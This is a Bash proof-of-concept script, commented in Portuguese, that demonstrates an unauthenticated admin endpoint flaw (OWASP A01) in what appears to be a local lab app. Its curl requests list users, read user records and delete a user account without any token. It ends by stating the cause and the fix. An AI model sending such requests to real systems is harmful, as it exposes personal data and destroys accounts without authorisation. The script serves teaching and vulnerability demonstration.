#!/usr/bin/env bash
# Demonstração de Endpoint Admin sem Autenticação — OWASP A01
# Vulnerabilidade V3: GET /admin/usuarios e DELETE /admin/usuarios/{id} não exigem token
set -euo pipefail

BASE_URL="http://localhost:8001"

sep() { echo -e "\n\033[1;33m─── $* ───\033[0m\n"; }

sep "1. Listando todos os usuários SEM nenhum token"
echo "Nenhum header Authorization. Qualquer pessoa na internet pode fazer isso:"
curl -s "$BASE_URL/admin/usuarios" | python3 -m json.tool

sep "2. Verificando usuário pedro.alves antes da deleção (id=4)"
curl -s "$BASE_URL/usuarios/4" | python3 -m json.tool

sep "3. Deletando pedro.alves (id=4) SEM autenticação"
echo "Executando: DELETE /admin/usuarios/4  (sem token)"
HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
  -X DELETE "$BASE_URL/admin/usuarios/4")
echo "HTTP Status: $HTTP_CODE"

sep "4. Confirmando que pedro.alves foi removido"
HTTP_VERIFY=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/usuarios/4")
if [ "$HTTP_VERIFY" = "404" ]; then
  echo "Usuário deletado com sucesso. HTTP 404 confirmado."
else
  echo "HTTP Status: $HTTP_VERIFY"
  curl -s "$BASE_URL/usuarios/4" | python3 -m json.tool
fi

sep "5. Acessando GET /usuarios/{id} SEM autenticação (V3 também)"
echo "Qualquer usuário pode ver dados de outro sem se autenticar:"
curl -s "$BASE_URL/usuarios/1" | python3 -m json.tool

sep "Resultado"
echo "Qualquer pessoa pode listar todos os usuários, ver dados individuais e deletar contas"
echo "sem precisar de nenhum token ou credencial."
echo "Causa:    endpoints admin não têm Depends(requer_admin) ou Depends(usuario_do_token)."
echo "Correção: adicionar dependency de autenticação + verificação de role='admin' em"
echo "          todos os endpoints /admin/* e exigir token nos endpoints /usuarios/{id}."
